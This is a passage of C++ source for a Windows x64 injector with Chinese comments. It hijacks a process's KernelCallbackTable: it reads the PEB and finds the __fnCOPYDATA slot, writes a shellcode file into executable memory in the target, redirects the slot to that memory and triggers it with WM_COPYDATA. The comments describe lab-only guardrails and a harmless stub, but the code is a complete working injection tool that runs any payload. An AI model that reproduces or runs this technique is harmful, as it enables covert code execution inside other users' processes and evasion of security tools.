        } else if (i < s.size() && (std::isdigit(static_cast<unsigned char>(s[i])) || s[i] == '-')) {
            size_t beg = i;
            if (s[i] == '-') ++i;
            while (i < s.size() && std::isdigit(static_cast<unsigned char>(s[i]))) ++i;
            if (i < s.size() && s[i] == '.') { ++i; while (i < s.size() && std::isdigit(static_cast<unsigned char>(s[i]))) ++i; }
            v.text = s.substr(beg, i - beg); v.isNumber = true;
        } else if (s.compare(i, 4, "true") == 0) { v.text = "true"; v.isBool = true; i += 4; }
        else if (s.compare(i, 5, "false") == 0) { v.text = "false"; v.isBool = true; i += 5; }
        else { err = "E_JSON: nested or unsupported value"; return false; }
        if (out.count(key)) { err = "E_JSON: duplicate key"; return false; }
        out[key] = v;
        SkipWs();
        if (i < s.size() && s[i] == ',') { ++i; SkipWs(); continue; }
        if (i < s.size() && s[i] == '}') { ++i; break; }
        err = "E_JSON: missing comma or brace"; return false;
    }
    SkipWs();
    if (i != s.size()) { err = "E_JSON: trailing content"; return false; }
    return true;
}
bool ParseUint32(const std::string& t, uint32_t& v) {
    if (t.empty() || t.size() > 10 || t[0] == '-' || t[0] == '+') return false;
    unsigned long long acc = 0;
    for (char c : t) {
        if (!std::isdigit(static_cast<unsigned char>(c))) return false;
        acc = acc * 10 + static_cast<unsigned int>(c - '0');
        if (acc > 0xFFFFFFFFULL) return false;
    }
    v = static_cast<uint32_t>(acc); return true;
}
bool ParseLogLevel(const std::string& v, int& level) {
    if (v == "DEBUG") { level = kDebug; return true; }
    if (v == "INFO") { level = kInfo; return true; }
    if (v == "WARN") { level = kWarn; return true; }
    if (v == "ERROR") { level = kError; return true; }
    return false;
}
bool GetEnv(const char* name, std::string& v) {
    const char* p = std::getenv(name);
    if (!p || !*p) return false;
    v = p; return true;
}
// ===== 4) RAII 守卫：析构顺序为先恢复槽位、再释放远程页、最后关句柄 =====
struct HandleGuard {
    HANDLE h;
    explicit HandleGuard(HANDLE x) : h(x) {}
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
    HandleGuard(const HandleGuard&) = delete;
    HandleGuard& operator=(const HandleGuard&) = delete;
};
struct RemoteMemGuard {
    HANDLE hProc; PVOID base; bool armed;
    ~RemoteMemGuard() { if (armed && base && hProc) VirtualFreeEx(hProc, base, 0, MEM_RELEASE); }
};
struct SlotRestoreGuard {
    HANDLE hProc; PNtWriteVirtualMemory pWrite; PNtReadVirtualMemory pRead;
    PVOID slotAddr; ULONG_PTR original; bool armed = false;
    bool Restore(const Logger& log, uint32_t pid) {
        if (!armed) return true;
        SIZE_T written = 0;
        NTSTATUS st = pWrite(hProc, slotAddr, &original, sizeof(ULONG_PTR), &written);
        if (!NT_SUCCESS(st) || written != sizeof(ULONG_PTR)) {
            log.Emit(kError, "slot.restore_fail", RcFromNtStatus(st), "restore original callback slot failed", std::string("E_NTSTATUS: ") + NtStatusName(st) + " " + HexStatus(st), NumField("pid", pid) + "," + NumField("nt_status", static_cast<unsigned int>(st)));
            armed = false; return false; // 不释放远程页，避免目标后续回调悬空
        }
        ULONG_PTR readBack = 0; SIZE_T got = 0;
        st = pRead(hProc, slotAddr, &readBack, sizeof(ULONG_PTR), &got);
        bool ok = NT_SUCCESS(st) && got == sizeof(ULONG_PTR) && readBack == original;
        log.Emit(ok ? kInfo : kError, ok ? "slot.restored" : "slot.restore_verify_fail", ok ? kExitOk : kExitVerify, ok ? "original callback pointer restored and verified" : "restore read-back mismatch", "", NumField("pid", pid) + "," + NumField("slot_original", static_cast<unsigned long long>(original)));
        armed = false; return ok;
    }
};
// ===== 5) 护栏、模块与窗口查询 =====
bool IsBlockedImage(const std::wstring& name) {
    static const wchar_t* kBlocked[] = {
        L"system", L"registry", L"memcompression", L"smss.exe", L"csrss.exe",
        L"wininit.exe", L"services.exe", L"lsass.exe", L"winlogon.exe",
        L"svchost.exe", L"lsaiso.exe", L"dwm.exe", L"explorer.exe"
    };
    for (const wchar_t* b : kBlocked) if (name == b) return true;
    return false;
}
bool IsCanonicalUserAddress(ULONG_PTR a) {
    return a != 0 && (a % sizeof(ULONG_PTR)) == 0 && a <= 0x00007FFFFFFFFFFFULL;
}
// 校验 __fnCOPYDATA 原指针确在目标 user32.dll 内，防止误用错误槽位索引。
bool IsInsideUser32(ULONG_PTR addr, DWORD pid) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return false;
    HandleGuard g(snap); MODULEENTRY32W me{}; me.dwSize = sizeof(me);
    for (BOOL ok = Module32FirstW(snap, &me); ok; ok = Module32NextW(snap, &me)) {
        if (_wcsicmp(me.szModule, L"user32.dll") == 0) {
            ULONG_PTR base = reinterpret_cast<ULONG_PTR>(me.modBaseAddr);
            return addr >= base && addr < base + me.modBaseSize;
        }
    }
    return false;
}
struct WindowSearch { DWORD pid = 0; HWND found = nullptr; };
BOOL CALLBACK EnumWindowCb(HWND hwnd, LPARAM lp) {
    auto* s = reinterpret_cast<WindowSearch*>(lp); DWORD pid = 0;
    if (GetWindowThreadProcessId(hwnd, &pid) != 0 && pid == s->pid && IsWindowVisible(hwnd) && GetWindow(hwnd, GW_OWNER) == nullptr && !s->found) {
        s->found = hwnd; // 取目标 PID 的首个可见顶层窗口
    }
    return TRUE;
}
bool LoadNativeApi(NativeApi& api) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return false;
    api.QueryInformationProcess = reinterpret_cast<PNtQueryInformationProcess>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    api.ReadVirtualMemory = reinterpret_cast<PNtReadVirtualMemory>(GetProcAddress(ntdll, "NtReadVirtualMemory"));
    api.WriteVirtualMemory = reinterpret_cast<PNtWriteVirtualMemory>(GetProcAddress(ntdll, "NtWriteVirtualMemory"));
    api.RtlGetVersion = reinterpret_cast<PRtlGetVersion>(GetProcAddress(ntdll, "RtlGetVersion"));
    return api.QueryInformationProcess && api.ReadVirtualMemory && api.WriteVirtualMemory && api.RtlGetVersion;
}
uint32_t LocalBuildNumber(const NativeApi& api) {
    RTL_OSVERSIONINFOW vi{}; vi.dwOSVersionInfoSize = sizeof(vi);
    return api.RtlGetVersion(&vi) == 0 ? vi.dwBuildNumber : 0;
}
bool LoadPayload(const std::string& path, std::vector<unsigned char>& data, int& rc, std::string& err) {
    if (path.empty() || path.size() > 260) { rc = kExitArg; err = "E_ARG: shellcode_file path invalid"; return false; }
    std::ifstream f(path, std::ios::binary | std::ios::ate);
    if (!f) {
        rc = (GetLastError() == ERROR_ACCESS_DENIED) ? kExitPerm : kExitArg;
        err = "E_NOT_FOUND: cannot open shellcode_file"; return false;
    }
    std::streamoff size = f.tellg();
    if (size < 1 || static_cast<unsigned long long>(size) > kMaxPayloadBytes) {
        rc = kExitVerify; err = "E_VERIFY: payload size must be 1 B..16 MiB"; return false;
    }
    data.resize(static_cast<size_t>(size));
    f.seekg(0, std::ios::beg); f.read(reinterpret_cast<char*>(data.data()), size);
    if (static_cast<size_t>(f.gcount()) != data.size()) {
        rc = kExitVerify; err = "E_VERIFY: short read of shellcode_file"; return false;
    }
    return true;
}
bool ReadRemoteExact(const NativeApi& api, HANDLE hProc, PVOID addr, PVOID buf, SIZE_T len) {
    SIZE_T got = 0;
    return NT_SUCCESS(api.ReadVirtualMemory(hProc, addr, buf, len, &got)) && got == len;
}
// ===== 6) 配置合并：命令行 > CSKF_* 环境变量 > JSON > 编译期默认宏 =====
struct Cli {
    bool pid = false, shellcode = false, config = false, logLevel = false, labRoot = false, timeout = false;
    bool build = false, pebParams = false, pebCallback = false, paramsCallback = false, slot = false;
    uint32_t pidVal = 0, buildVal = 0, pebParamsVal = 0, pebCallbackVal = 0, paramsCallbackVal = 0, slotVal = 0, timeoutVal = 5000;
    std::string shellcodeVal, configVal, logLevelVal, labRootVal;
    bool selfTest = false, help = false;
};
int ParseCli(int argc, char** argv, Cli& c) {
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto Val = [&](std::string& out) -> bool {
            if (i + 1 >= argc) return false;
            out = argv[++i]; return true;
        };
        auto Uint = [&](uint32_t& out) -> bool {
            std::string v; return Val(v) && ParseUint32(v, out);
        };
        if (a == "--help") { c.help = true; break; }
        else if (a == "--selftest") c.selfTest = true;
        else if (a == "--pid") { if (!Uint(c.pidVal)) return kExitArg; c.pid = true; }
        else if (a == "--shellcode") { if (!Val(c.shellcodeVal)) return kExitArg; c.shellcode = true; }
        else if (a == "--config") { if (!Val(c.configVal)) return kExitArg; c.config = true; }
        else if (a == "--log-level") { int lvl = 0; if (!Val(c.logLevelVal) || !ParseLogLevel(c.logLevelVal, lvl)) return kExitArg; c.logLevel = true; }
        else if (a == "--lab-root") { if (!Val(c.labRootVal)) return kExitArg; c.labRoot = true; }
        else if (a == "--timeout-ms") { if (!Uint(c.timeoutVal) || c.timeoutVal < 100 || c.timeoutVal > 600000) return kExitArg; c.timeout = true; }
        else if (a == "--build-number") { if (!Uint(c.buildVal)) return kExitArg; c.build = true; }
        else if (a == "--peb-params-offset") { if (!Uint(c.pebParamsVal)) return kExitArg; c.pebParams = true; }
        else if (a == "--peb-callback-offset") { if (!Uint(c.pebCallbackVal)) return kExitArg; c.pebCallback = true; }
        else if (a == "--params-callback-offset") { if (!Uint(c.paramsCallbackVal)) return kExitArg; c.paramsCallback = true; }
        else if (a == "--slot-index") { if (!Uint(c.slotVal)) return kExitArg; c.slot = true; }
        else return kExitArg; // 未知参数或缺值 -> 1 (E_ARG)
    }
    return kExitOk;
}
bool ApplyJsonUint(const JsonObject& o, const char* key, uint32_t& v, bool& set) {
    auto it = o.find(key); if (it == o.end()) return true;
    if (!it->second.isNumber || !ParseUint32(it->second.text, v)) return false;
    set = true; return true;
}
bool ApplyEnvUint(const char* env, uint32_t& v, bool& set) {
    std::string s; if (!GetEnv(env, s)) return true;
    if (!ParseUint32(s, v)) return false;
    set = true; return true;
}
int MergeConfig(int argc, char** argv, Config& cfg, const Logger& log) {
    Cli c; int r = ParseCli(argc, argv, c);
    if (r != kExitOk || c.help) { cfg.help = c.help; return r; }
    cfg.selfTest = c.selfTest;
    // 编译期默认宏（仅 D02 固定占位符有靶场默认；布局值无默认）
#ifdef CSKF_LOG_LEVEL_DEFAULT
    ParseLogLevel(CSKF_LOG_LEVEL_DEFAULT, cfg.logLevel);
#endif
#ifdef CSKF_CONFIG_DEFAULT
    cfg.configFile = CSKF_CONFIG_DEFAULT;
#endif
    std::string envConfig;
    bool hasEnvConfig = GetEnv("CSKF_CONFIG", envConfig);
    if (hasEnvConfig) cfg.configFile = envConfig;
    if (c.config) cfg.configFile = c.configVal; // --config 优先于 CSKF_CONFIG
    bool explicitConfig = c.config || hasEnvConfig;
    // JSON 层：显式指定不存在退出 1；默认路径不存在跳过；语法错误退出 3。
    JsonObject json;
    std::ifstream f(cfg.configFile, std::ios::binary | std::ios::ate);
    if (!f) {
        if (explicitConfig) {
            log.Emit(kError, "fatal", kExitArg, "explicit config file missing", "E_ARG: --config not readable");
            return kExitArg;
        }
    } else {
        std::streamoff size = f.tellg();
        std::string text(size > 0 ? static_cast<size_t>(size) : 0, '\0');
        f.seekg(0, std::ios::beg); f.read(&text[0], text.size());
        std::string err;
        if (!ParseJsonObject(text, json, err)) {
            log.Emit(kError, "fatal", kExitVerify, "invalid config JSON", err);
            return kExitVerify;
        }
    }
    bool dummy = false;
    auto JsonUint = [&](const char* k, uint32_t& v, bool& set) -> bool {
        return ApplyJsonUint(json, k, v, set);
    };
    auto JsonStr = [&](const char* k, std::string& v) -> bool {
        auto it = json.find(k); if (it == json.end()) return true;
        if (!it->second.isString) return false;
        v = it->second.text; return true;
    };
    if (!JsonUint("target_pid", cfg.targetPid, dummy) || !JsonUint("build_number", cfg.layout.buildNumber, cfg.layout.buildNumberSet) || !JsonUint("peb_params_offset", cfg.layout.pebParamsOffset, cfg.layout.pebParamsOffsetSet) || !JsonUint("peb_callback_offset", cfg.layout.pebCallbackOffset, cfg.layout.pebCallbackOffsetSet) || !JsonUint("params_callback_offset", cfg.layout.paramsCallbackOffset, cfg.layout.paramsCallbackOffsetSet) || !JsonUint("slot_index", cfg.layout.copyDataSlotIndex, cfg.layout.copyDataSlotIndexSet) || !JsonUint("timeout_ms", cfg.timeoutMs, dummy) || !JsonStr("shellcode_file", cfg.shellcodeFile) || !JsonStr("lab_root", cfg.labRoot)) {
        log.Emit(kError, "fatal", kExitVerify, "config field type mismatch", "E_VERIFY: integer/string expected");
        return kExitVerify;
    }
    std::string jl;
    if (json.count("log_level")) {
        jl = json["log_level"].text;
        if (!json["log_level"].isString || !ParseLogLevel(jl, cfg.logLevel)) {
            log.Emit(kError, "fatal", kExitVerify, "invalid log_level", "E_VERIFY: enum");
            return kExitVerify;
        }
    }
    int unknown = 0;
    static const char* kKnown[] = {"target_pid", "shellcode_file", "log_level", "build_number",
        "peb_params_offset", "peb_callback_offset", "params_callback_offset", "slot_index",
        "timeout_ms", "lab_root"};
    for (const auto& kv : json) {
        bool known = false;
        for (const char* k : kKnown) if (kv.first == k) { known = true; break; }
        if (!known) ++unknown;
    }
    if (unknown) log.Emit(kWarn, "config.unknown", kExitOk, "unknown config fields ignored", "", NumField("count", static_cast<unsigned long long>(unknown)));
    // 环境变量层：数字解析失败退出 3 (E_VERIFY)。
    std::string e;
    if (!ApplyEnvUint("CSKF_TARGET_PID", cfg.targetPid, dummy) || !ApplyEnvUint("CSKF_BUILD_NUMBER", cfg.layout.buildNumber, cfg.layout.buildNumberSet) || !ApplyEnvUint("CSKF_PEB_PARAMS_OFFSET", cfg.layout.pebParamsOffset, cfg.layout.pebParamsOffsetSet) || !ApplyEnvUint("CSKF_PEB_CALLBACK_OFFSET", cfg.layout.pebCallbackOffset, cfg.layout.pebCallbackOffsetSet) || !ApplyEnvUint("CSKF_PARAMS_CALLBACK_OFFSET", cfg.layout.paramsCallbackOffset, cfg.layout.paramsCallbackOffsetSet) || !ApplyEnvUint("CSKF_COPYDATA_SLOT_INDEX", cfg.layout.copyDataSlotIndex, cfg.layout.copyDataSlotIndexSet) || !ApplyEnvUint("CSKF_TIMEOUT_MS", cfg.timeoutMs, dummy)) {
        log.Emit(kError, "fatal", kExitVerify, "bad CSKF_* numeric env", "E_VERIFY");
        return kExitVerify;
    }
    if (GetEnv("CSKF_SHELLCODE_FILE", e)) cfg.shellcodeFile = e;
    if (GetEnv("CSKF_LAB_ROOT", e)) cfg.labRoot = e;
    if (GetEnv("CSKF_LOG_LEVEL", e) && !ParseLogLevel(e, cfg.logLevel)) {
        log.Emit(kError, "fatal", kExitVerify, "bad CSKF_LOG_LEVEL", "E_VERIFY"); return kExitVerify;
    }
    if (cfg.timeoutMs < 100 || cfg.timeoutMs > 600000) {
        log.Emit(kError, "fatal", kExitVerify, "timeout_ms out of 100..600000", "E_VERIFY"); return kExitVerify;
    }
    // 命令行层最终覆盖（最高优先级）
    if (c.pid) cfg.targetPid = c.pidVal;
    if (c.shellcode) cfg.shellcodeFile = c.shellcodeVal;
    if (c.logLevel) ParseLogLevel(c.logLevelVal, cfg.logLevel);
    if (c.labRoot) cfg.labRoot = c.labRootVal;
    if (c.timeout) cfg.timeoutMs = c.timeoutVal;
    if (c.build) { cfg.layout.buildNumber = c.buildVal; cfg.layout.buildNumberSet = true; }
    if (c.pebParams) { cfg.layout.pebParamsOffset = c.pebParamsVal; cfg.layout.pebParamsOffsetSet = true; }
    if (c.pebCallback) { cfg.layout.pebCallbackOffset = c.pebCallbackVal; cfg.layout.pebCallbackOffsetSet = true; }
    if (c.paramsCallback) { cfg.layout.paramsCallbackOffset = c.paramsCallbackVal; cfg.layout.paramsCallbackOffsetSet = true; }
    if (c.slot) { cfg.layout.copyDataSlotIndex = c.slotVal; cfg.layout.copyDataSlotIndexSet = true; }
    log.minLevel = cfg.logLevel;
    // 合并后校验：必填占位符与布局范围。布局不可核实则退出 3，不回退硬编码。
    if (cfg.targetPid == 0 || cfg.targetPid == 4 || cfg.targetPid == GetCurrentProcessId() || cfg.shellcodeFile.empty()) {
        log.Emit(kError, "fatal", kExitArg, "missing or invalid required placeholder", "E_ARG: target_pid/shellcode_file");
        return kExitArg;
    }
    if (!cfg.layout.Complete()) {
        log.Emit(kError, "layout.unverified", kExitVerify, "build number and layout offsets must be verified on target build", "E_VERIFY: provide --build-number/--peb-params-offset/--peb-callback-offset/--params-callback-offset/--slot-index");
        return kExitVerify;
    }
    const LayoutConfig& L = cfg.layout;
    bool sane = L.buildNumber >= 1000 && L.buildNumber <= 99999 &&
        L.pebParamsOffset <= 0x100 && (L.pebParamsOffset % 8) == 0 &&
        L.pebCallbackOffset <= 0x100 && (L.pebCallbackOffset % 8) == 0 &&
        L.paramsCallbackOffset <= 0x400 && (L.paramsCallbackOffset % 8) == 0 &&
        L.copyDataSlotIndex <= 8191 &&
        L.pebParamsOffset + 8 <= kPebReadSize && L.pebCallbackOffset + 8 <= kPebReadSize &&
        L.paramsCallbackOffset + 8 <= kParamsReadSize &&
        (static_cast<size_t>(L.copyDataSlotIndex) + 1) * sizeof(ULONG_PTR) <= kMaxTableBytes;
    if (!sane) {
        log.Emit(kError, "layout.range", kExitVerify, "layout offsets or slot index out of range", "E_VERIFY: verify with target build symbols/debugger");
        return kExitVerify;
    }
    log.Emit(kInfo, "config.loaded", kExitOk, "config merged", "", NumField("pid", cfg.targetPid) + "," + NumField("os_build", L.buildNumber) +"," + NumField("slot_index", L.copyDataSlotIndex) + "," + NumField("bytes", cfg.timeoutMs));
    return kExitOk;
}
// ===== 7) 主流程 =====
int Run(const Config& cfg, const Logger& log) {
    NativeApi api{};
    if (!LoadNativeApi(api)) {
        log.Emit(kError, "api.fail", kExitVerify, "ntdll exports unavailable", "E_VERIFY: Nt* export resolve failed");
        return kExitVerify;
    }
    uint32_t osBuild = LocalBuildNumber(api);
    if (osBuild == 0 || osBuild != cfg.layout.buildNumber) {
        log.Emit(kError, "os.build_mismatch", kExitVerify, "configured build number does not match local OS build", "E_VERSION: verify layout on target build", NumField("os_build", osBuild) + "," + NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    std::vector<unsigned char> payload;
    int rc = kExitOk; std::string err;
    if (!LoadPayload(cfg.shellcodeFile, payload, rc, err)) {
        log.Emit(kError, "payload.load", rc, "failed to load local shellcode file", err); return rc;
    }
    if (cfg.selfTest) {
        log.Emit(kInfo, "selftest.ok", kExitOk, "config, payload and ntdll exports verified; no process access", "", NumField("bytes", payload.size()) + "," + NumField("os_build", osBuild));
        return kExitOk;
    }
    // 0x438 = QUERY_INFORMATION | VM_READ | VM_WRITE | VM_OPERATION；不请求 CREATE_THREAD。
    HANDLE rawProc = OpenProcess(0x438, FALSE, cfg.targetPid);
    if (!rawProc) {
        DWORD e = GetLastError(); int r = RcFromWin32(e);
        log.Emit(kError, "openprocess.fail", r, "OpenProcess failed", "E_PERM or E_INTERNAL: OpenProcess denied", NumField("pid", cfg.targetPid) + "," + NumField("nt_status", e));
        return r;
    }
    HandleGuard procGuard(rawProc); HANDLE hProc = rawProc;
    // 护栏 1：目标映像名、可选 lab-root 前缀与受保护级别。
    wchar_t imagePath[MAX_PATH] = {}; DWORD imgLen = MAX_PATH;
    if (!QueryFullProcessImageNameW(hProc, 0, imagePath, &imgLen)) {
        log.Emit(kError, "target.info", kExitPerm, "QueryFullProcessImageNameW failed", "E_PERM: cannot identify target image", NumField("pid", cfg.targetPid));
        return kExitPerm;
    }
    std::wstring wp(imagePath);
    std::transform(wp.begin(), wp.end(), wp.begin(), [](wchar_t ch) { return static_cast<wchar_t>(std::towlower(ch)); });
    size_t slash = wp.find_last_of(L"\\/");
    if (IsBlockedImage(slash == std::wstring::npos ? wp : wp.substr(slash + 1))) {
        log.Emit(kError, "target.reject", kExitArg, "system critical image rejected", "E_ARG: blocked target image", NumField("pid", cfg.targetPid));
        return kExitArg;
    }
    if (!cfg.labRoot.empty()) {
        std::string root(cfg.labRoot.begin(), cfg.labRoot.end()), img(imagePath, imagePath + imgLen);
        auto Lower = [](unsigned char ch) { return static_cast<char>(std::tolower(ch)); };
        std::transform(root.begin(), root.end(), root.begin(), Lower);
        std::transform(img.begin(), img.end(), img.begin(), Lower);
        if (img.rfind(root, 0) != 0) {
            log.Emit(kError, "target.lab_root_reject", kExitArg, "target image outside configured lab root", "E_ARG: only self-built lab test processes allowed", NumField("pid", cfg.targetPid));
            return kExitArg;
        }
    }
    USHORT localMachine = 0, nativeMachine = 0, targetMachine = 0, targetNative = 0;
    if (!IsWow64Process2(GetCurrentProcess(), &localMachine, &nativeMachine) || !IsWow64Process2(hProc, &targetMachine, &targetNative) || localMachine != IMAGE_FILE_MACHINE_AMD64 || targetMachine != IMAGE_FILE_MACHINE_UNKNOWN || targetNative != IMAGE_FILE_MACHINE_AMD64) {
        log.Emit(kError, "arch.fail", kExitVerify, "x64-to-x64 requirement not met", "E_VERIFY: IsWow64Process2 failed or non-AMD64 target", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    BYTE prot[8] = {}; ULONG protLen = 0; // ProcessProtectionInformation=0x3D，首字节低 3 位为 Type
    NTSTATUS st = api.QueryInformationProcess(hProc, 0x3D, prot, sizeof(prot), &protLen);
    if (NT_SUCCESS(st) && protLen >= 4 && (prot[0] & 0x07) != 0) {
        log.Emit(kError, "protection.reject", kExitPerm, "protected/PPL process rejected", "E_PERM: ProcessProtectionInformation Type != 0", NumField("pid", cfg.targetPid));
        return kExitPerm;
    }
    // 调用链 1：ProcessBasicInformation(0) 取目标 PEB 地址；核对 48 字节返回长度。
    ProcessBasicInformationX64 pbi{}; ULONG retLen = 0;
    st = api.QueryInformationProcess(hProc, 0, &pbi, sizeof(pbi), &retLen);
    if (!NT_SUCCESS(st) || retLen != sizeof(pbi) || !IsCanonicalUserAddress(pbi.PebBaseAddress)) {
        log.Emit(kError, "pbi.fail", RcFromNtStatus(st), "NtQueryInformationProcess(ProcessBasicInformation) failed", std::string("E_NTSTATUS: ") + NtStatusName(st) + " " + HexStatus(st), NumField("pid", cfg.targetPid) + "," + NumField("nt_status", static_cast<unsigned int>(st)));
        return RcFromNtStatus(st);
    }
    // 调用链 2：NtReadVirtualMemory 读 PEB，取 ProcessParameters 与 KernelCallbackTable。
    unsigned char pebBuf[kPebReadSize] = {};
    if (!ReadRemoteExact(api, hProc, reinterpret_cast<PVOID>(pbi.PebBaseAddress), pebBuf, sizeof(pebBuf))) {
        log.Emit(kError, "peb.read_fail", kExitVerify, "cannot read target PEB", "E_VERIFY: NtReadVirtualMemory on PEB failed", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    ULONG_PTR pebParams = 0, kctFromPeb = 0;
    std::memcpy(&pebParams, pebBuf + cfg.layout.pebParamsOffset, sizeof(ULONG_PTR));
    std::memcpy(&kctFromPeb, pebBuf + cfg.layout.pebCallbackOffset, sizeof(ULONG_PTR));
    if (!IsCanonicalUserAddress(pebParams) || !IsCanonicalUserAddress(kctFromPeb)) {
        log.Emit(kError, "peb.fields_invalid", kExitVerify, "PEB ProcessParameters or KernelCallbackTable pointer invalid", "E_VERIFY: re-check offsets on target build", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    // 调用链 3：读 RTL_USER_PROCESS_PARAMETERS，与 PEB 路径交叉核对回调表指针。
    // 清单提及的 RTL_USER_PROCESS_PARAMETERS+0x78 与通用 x64 布局冲突，
    // 故只采信经配置复核的偏移，并以双路径一致性作硬校验。
    unsigned char paramsBuf[kParamsReadSize] = {};
    if (!ReadRemoteExact(api, hProc, reinterpret_cast<PVOID>(pebParams), paramsBuf, sizeof(paramsBuf))) {
        log.Emit(kError, "params.read_fail", kExitVerify, "cannot read RTL_USER_PROCESS_PARAMETERS", "E_VERIFY: NtReadVirtualMemory on ProcessParameters failed", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    ULONG_PTR kctFromParams = 0;
    std::memcpy(&kctFromParams, paramsBuf + cfg.layout.paramsCallbackOffset, sizeof(ULONG_PTR));
    if (kctFromParams != kctFromPeb) {
        log.Emit(kError, "layout.verify", kExitVerify, "callback table pointer mismatch between PEB and ProcessParameters", "E_VERIFY: layout offsets do not match target build", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    // 调用链 4：读回调表前 (slotIndex+1)*8 字节，保存 __fnCOPYDATA 原指针。
    SIZE_T tableBytes = (static_cast<size_t>(cfg.layout.copyDataSlotIndex) + 1) * sizeof(ULONG_PTR);
    std::vector<unsigned char> tableBuf(tableBytes, 0);
    if (!ReadRemoteExact(api, hProc, reinterpret_cast<PVOID>(kctFromPeb), tableBuf.data(), tableBuf.size())) {
        log.Emit(kError, "table.read_fail", kExitVerify, "cannot read KernelCallbackTable", "E_VERIFY: NtReadVirtualMemory on callback table failed", NumField("pid", cfg.targetPid));
        return kExitVerify;
    }
    PVOID slotAddr = reinterpret_cast<unsigned char*>(kctFromPeb) +
                     static_cast<size_t>(cfg.layout.copyDataSlotIndex) * sizeof(ULONG_PTR);
    ULONG_PTR originalSlot = 0;
    std::memcpy(&originalSlot, tableBuf.data() +
                static_cast<size_t>(cfg.layout.copyDataSlotIndex) * sizeof(ULONG_PTR), sizeof(ULONG_PTR));
    if (!IsCanonicalUserAddress(originalSlot) || !IsInsideUser32(originalSlot, cfg.targetPid)) {
        log.Emit(kError, "slot.verify", kExitVerify, "original callback slot does not point into user32.dll", "E_VERIFY: wrong slot index or unverified table layout", NumField("pid", cfg.targetPid) + "," + NumField("slot_index", cfg.layout.copyDataSlotIndex));
        return kExitVerify;
    }
    log.Emit(kInfo, "table.verified", kExitOk, "PEB, ProcessParameters and __fnCOPYDATA slot cross-checked", "", NumField("pid", cfg.targetPid) + "," +NumField("peb", static_cast<unsigned long long>(pbi.PebBaseAddress)) + "," +NumField("callback_table", static_cast<unsigned long long>(kctFromPeb)) + "," +NumField("slot_index", cfg.layout.copyDataSlotIndex) + "," +NumField("slot_original", static_cast<unsigned long long>(originalSlot)));
    // 触发前确认目标有可见顶层窗口；无窗口时直接退出，不改动回调表。
    WindowSearch search; search.pid = cfg.targetPid;
    EnumWindows(EnumWindowCb, reinterpret_cast<LPARAM>(&search));
    if (!search.found) {
        log.Emit(kError, "window.not_found", kExitArg, "no visible top-level window for target PID", "E_NOT_FOUND: target needs user32 window and message loop", NumField("pid", cfg.targetPid));
        return kExitArg;
    }
    HWND hwnd = search.found;
    // 调用链 5：VirtualAllocEx + WriteProcessMemory 写自备无害桩，刷新指令缓存。
    PVOID remoteBase = VirtualAllocEx(hProc, nullptr, payload.size(),
                                      MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteBase) {
        DWORD e = GetLastError(); int r = RcFromWin32(e);
        log.Emit(kError, "alloc.fail", r, "VirtualAllocEx failed", "E_PERM or E_INTERNAL: remote executable allocation denied", NumField("pid", cfg.targetPid) + "," + NumField("nt_status", e));
        return r;
    }
    RemoteMemGuard memGuard{hProc, remoteBase, true};
    SIZE_T written = 0;
    if (!WriteProcessMemory(hProc, remoteBase, payload.data(), payload.size(), &written) || written != payload.size()) {
        DWORD e = GetLastError();
        int r = (written != payload.size()) ? kExitVerify : RcFromWin32(e);
        log.Emit(kError, "write.fail", r, "WriteProcessMemory failed or short write", "E_VERIFY or E_PERM: payload write incomplete", NumField("pid", cfg.targetPid) + "," + NumField("bytes", written));
        return r;
    }
    FlushInstructionCache(hProc, remoteBase, payload.size());
    log.Emit(kInfo, "payload.ready", kExitOk, "shellcode written to remote executable page", "", NumField("pid", cfg.targetPid) + "," +NumField("remote_base", reinterpret_cast<unsigned long long>(remoteBase)) + "," +NumField("bytes", payload.size()));
    // 调用链 6：NtWriteVirtualMemory 覆写单个回调槽位，并启用恢复守卫。
    SlotRestoreGuard restoreGuard{hProc, api.WriteVirtualMemory, api.ReadVirtualMemory, slotAddr, originalSlot};
    PVOID newSlot = remoteBase; written = 0;
    st = api.WriteVirtualMemory(hProc, slotAddr, &newSlot, sizeof(ULONG_PTR), &written);
    if (!NT_SUCCESS(st) || written != sizeof(ULONG_PTR)) {
        log.Emit(kError, "slot.overwrite_fail", RcFromNtStatus(st), "NtWriteVirtualMemory on callback slot failed", std::string("E_NTSTATUS: ") + NtStatusName(st) + " " + HexStatus(st), NumField("pid", cfg.targetPid) + "," + NumField("nt_status", static_cast<unsigned int>(st)));
        return RcFromNtStatus(st);
    }
    restoreGuard.armed = true;
    FlushInstructionCache(hProc, slotAddr, sizeof(ULONG_PTR));
    log.Emit(kInfo, "slot.overwritten", kExitOk, "callback slot replaced with remote stub", "", NumField("pid", cfg.targetPid) + "," + NumField("slot_index", cfg.layout.copyDataSlotIndex));
    // 调用链 7：跨进程 SendMessageTimeoutW(WM_COPYDATA) 触发。COPYDATASTRUCT
    // 由发送方持有、系统封送；lpData 仅用无害短串 "cskf"（4 字节）。
    const char kMsg[] = "cskf";
    COPYDATASTRUCT cds{};
    cds.dwData = static_cast<ULONG_PTR>(1);
    cds.cbData = static_cast<DWORD>(sizeof(kMsg) - 1);
    cds.lpData = const_cast<char*>(kMsg);
    DWORD_PTR msgResult = 0;
    SetLastError(0);
    BOOL sent = SendMessageTimeoutW(hwnd, WM_COPYDATA, 0, reinterpret_cast<LPARAM>(&cds),
                                    SMTO_ABORTIFHUNG | SMTO_BLOCK, cfg.timeoutMs, &msgResult);
    DWORD sendErr = GetLastError();
    bool restored = restoreGuard.Restore(log, cfg.targetPid);
    if (!sent) {
        // 超时/UIPI 被拒：尝试恢复槽位，但回调可能仍在执行，绝不释放远程页。
        memGuard.armed = false;
        int r = RcFromWin32(sendErr);
